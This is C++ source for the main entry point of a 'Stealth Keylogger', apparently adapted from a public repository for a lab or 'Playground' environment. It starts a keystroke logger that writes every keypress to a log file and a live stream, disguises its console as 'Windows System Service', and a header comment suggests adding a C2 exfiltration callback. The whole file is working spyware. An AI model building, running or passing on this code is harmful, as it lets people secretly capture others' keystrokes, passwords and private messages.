/*
 * Stealth Keylogger - Playground integration build
 * Upstream: https://github.com/28Zaaky/Stealth-Keylogger  (c) 28zaakypro@proton.me
 *
 * Patched for Playground:
 *   -tag <path>   explicit log file path instead of the random %TEMP% name
 *   -live <path>  JSONL live stream: one record per keypress, flushed at once.
 *                 The portal tails this (Tools tab -> Live keystrokes).
 *   callback left null in this build (file logging is the sink); wire a C2
 *   exfil here if desired -- Keylogger::Start(callback, true) takes one.
 */

#include <windows.h>
#include "Keylogger.h"

using namespace std;

static bool g_running = true;

static wstring WideArg(const char* s) {
    int n = MultiByteToWideChar(CP_UTF8, 0, s, -1, NULL, 0);
    wstring out(n > 0 ? n : 1, L'\0');
    if (n > 0) MultiByteToWideChar(CP_UTF8, 0, s, -1, &out[0], n);
    while (!out.empty() && out.back() == L'\0') out.pop_back();
    return out;
}

BOOL WINAPI ConsoleHandler(DWORD signal) {
    if (signal == CTRL_C_EVENT || signal == CTRL_BREAK_EVENT) {
        g_running = false;
        Keylogger::Stop();
        return TRUE;
    }
    return FALSE;
}

int main(int argc, char** argv) {
    SetConsoleTitleW(L"Windows System Service");
    SetConsoleCtrlHandler(ConsoleHandler, TRUE);

    wstring logPath, livePath;
    for (int i = 1; i < argc; ++i) {
        if (_stricmp(argv[i], "-tag") == 0 && i + 1 < argc) {
            logPath = WideArg(argv[++i]);
        } else if (_stricmp(argv[i], "-live") == 0 && i + 1 < argc) {
            livePath = WideArg(argv[++i]);
        }
    }

    if (!Keylogger::Start(nullptr, true, logPath, livePath)) return 1;

    MSG msg;
    while (g_running && GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    Keylogger::Stop();
    return 0;
}